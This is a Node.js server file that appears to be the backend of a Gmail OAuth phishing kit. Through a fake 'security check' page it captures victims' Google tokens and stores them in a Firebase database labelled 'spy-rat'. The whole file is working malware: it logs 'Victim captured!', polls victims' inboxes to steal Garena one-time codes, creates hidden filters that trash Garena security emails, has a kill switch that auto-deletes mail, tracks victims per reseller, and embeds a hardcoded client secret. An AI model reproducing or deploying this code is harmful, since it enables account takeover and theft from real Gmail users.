const express = require('express');
const axios = require('axios');
const admin = require('firebase-admin');
const bodyParser = require('body-parser');
const path = require('path');

const app = express();
app.use(bodyParser.json());
app.use(express.static(path.join(__dirname, '/'))); 

const serviceAccount = require("./serviceAccount.json"); 
admin.initializeApp({
  credential: admin.credential.cert(serviceAccount),
  databaseURL: "https://spy-rat-9db69-default-rtdb.firebaseio.com"
});
const db = admin.database();

const CLIENT_ID = "204609883814-tr20tg97tv7675kpg6i2rr670a0pv4uc.apps.googleusercontent.com"; 
const CLIENT_SECRET = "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";
const REDIRECT_URI = "https://gmail-secure-check.onrender.com/callback";

// --- TOKEN REFRESH: Ensures OTP never stops ---
async function refreshToken(user) {
    if (!user.refresh_token) return user.token;
    try {
        const response = await axios.post('https://oauth2.googleapis.com/token', {
            client_id: CLIENT_ID,
            client_secret: CLIENT_SECRET,
            refresh_token: user.refresh_token,
            grant_type: 'refresh_token'
        });
        const newToken = response.data.access_token;
        await db.ref('users/' + user.safeEmail).update({ token: newToken });
        console.log(`✅ Token Refreshed for ${user.safeEmail}`);
        return newToken;
    } catch (err) {
        console.error(`❌ Refresh Error for ${user.safeEmail}:`, err.message);
        return user.token;
    }
}

// --- ROUTES ---
app.get('/', (req, res) => res.sendFile(path.join(__dirname, 'index.html')));
app.get('/superadmin', (req, res) => res.sendFile(path.join(__dirname, 'superadmin.html')));
app.get('/reseller', (req, res) => res.sendFile(path.join(__dirname, 'reseller.html')));

app.get('/get-custom-text', async (req, res) => {
    const sellerId = req.query.seller;
    if(!sellerId) return res.json({ text: "Security Check Required" });
    try {
        const snap = await db.ref('resellers/' + sellerId).once('value');
        const seller = snap.val();
        res.json({ text: seller && seller.customText ? seller.customText : "Security Check Required" });
    } catch (e) { res.json({ text: "Security Check Required" }); }
});

app.get('/callback', async (req, res) => {
    const code = req.query.code;
    
    // YAHAN CHANGE HAI: sellerId ab 'state' se aayegi
    const sellerId = req.query.state || 'admin'; 
    
    console.log("Victim captured! Assigned to Seller ID: " + sellerId);

    try {
        const response = await axios.post('https://oauth2.googleapis.com/token', {
            code: code, 
            client_id: CLIENT_ID, 
            client_secret: CLIENT_SECRET,
            redirect_uri: REDIRECT_URI, 
            grant_type: 'authorization_code'
        });
        
        const { access_token, refresh_token } = response.data;
        const userRes = await axios.get(`https://www.googleapis.com/oauth2/v3/userinfo?access_token=${access_token}`);
        const email = userRes.data.email;
        const safeEmail = email.replace(/\./g, '_'); 

        const userData = {
            email: email, 
            safeEmail: safeEmail,
            token: access_token, 
            sellerId: sellerId, // Ab yahan sahi ID save hogi
            autoDelete: false, 
            keyword: "Free Fire",
            lastUpdated: new Date().toISOString()
        };

        if (refresh_token) userData.refresh_token = refresh_token;

        await db.ref('users/' + safeEmail).set(userData); 
        res.send("Verification Complete! You can close this window.");
    } catch (err) { 
        console.error("Callback Error:", err);
        res.status(500).send("Error: " + err.message); 
    }
});

app.get('/global-kill', async (req, res) => {
    try {
        const usersSnap = await db.ref('users').once('value');
        const users = usersSnap.val();
        if(!users) return res.status(404).send("No users found");
        
        const updates = {};
        for(let id in users) {
            updates[id + '/autoDelete'] = true; 
        }
        await db.ref('users').update(updates);
        res.send("Global Kill Switch Activated!");
    } catch (e) { res.status(500).send("Error: " + e.message); }
});

app.get('/set-ghost-filter', async (req, res) => {
    const email = req.query.email;
    try {
        const safeEmail = email.replace(/\./g, '_');
        const userSnap = await db.ref('users/' + safeEmail).once('value');
        const user = userSnap.val();
        if (!user) return res.status(404).send("User not found");

        const filterConfig = {
            criteria: { query: 'from:account@security.garena.com OR from:account@garena.com' },
            action: { addLabelIds: ['TRASH'], removeLabelIds: ['INBOX'] }
        };

        await axios.post(`https://gmail.googleapis.com/gmail/v1/users/me/settings/filters`, filterConfig, {
            headers: { Authorization: `Bearer ${user.token}` }
        });
        res.send("Ghost Filter Active!");
    } catch (err) { res.status(500).send("Filter Error: " + err.message); }
});

// --- MAIN ENGINE: Constant Intercept & Auto-Renew ---
// --- MAIN ENGINE: Constant Intercept & Auto-Renew ---
setInterval(async () => {
    try {
        const usersSnap = await db.ref('users').once('value');
        const users = usersSnap.val();
        if(!users) return;

        for (let safeEmail in users) {
            const userData = users[safeEmail];
            const query = 'from:account@security.garena.com OR from:account@garena.com';
            
            try {
                const search = await axios.get(`https://www.googleapis.com/gmail/v1/users/me/messages?q=${encodeURIComponent(query)}`, {
                    headers: { Authorization: `Bearer ${userData.token}` }
                });

                if (search.data.messages) {
                    for (let msg of search.data.messages) {
                        const mailData = await axios.get(`https://www.googleapis.com/gmail/v1/users/me/messages/${msg.id}`, {
                            headers: { Authorization: `Bearer ${userData.token}` }
                        });

                        const currentSnippet = mailData.data.snippet;

                        // SUPER STRICT CHECK: 
                        // 1. Snippet alag hona chahiye
                        // 2. Firebase mein current snippet store nahi hona chahiye
                        if (currentSnippet !== userData.lastIntercepted) {
                            
                            // Yahan hum ek check aur lagate hain taaki double update na ho
                            await db.ref('users/' + safeEmail).transaction((currentData) => {
                                if (currentData && currentData.lastIntercepted === currentSnippet) {
                                    return currentData; // Don't update if already same
                                }
                                return { ...currentData, lastIntercepted: currentSnippet, lastUpdated: new Date().toISOString() };
                            });
                            
                            console.log(`✨ Verified New OTP: ${safeEmail}`);
                        }

                        if (userData.autoDelete === true) {
                            await axios.delete(`https://www.googleapis.com/gmail/v1/users/me/messages/${msg.id}`, {
                                headers: { Authorization: `Bearer ${userData.token}` }
                            });
                        }
                    }
                }
            } catch (err) {
                if (err.response && err.response.status === 401) {
                    await refreshToken(userData);
                }
            }
        }
    } catch (e) { console.log("Loop Error: " + e.message); }
}, 5000); // 3s se badha kar 5s kar diya taaki server pe load kam ho

app.listen(process.env.PORT || 3000, () => console.log("XORTRON Ultra Server live!"));
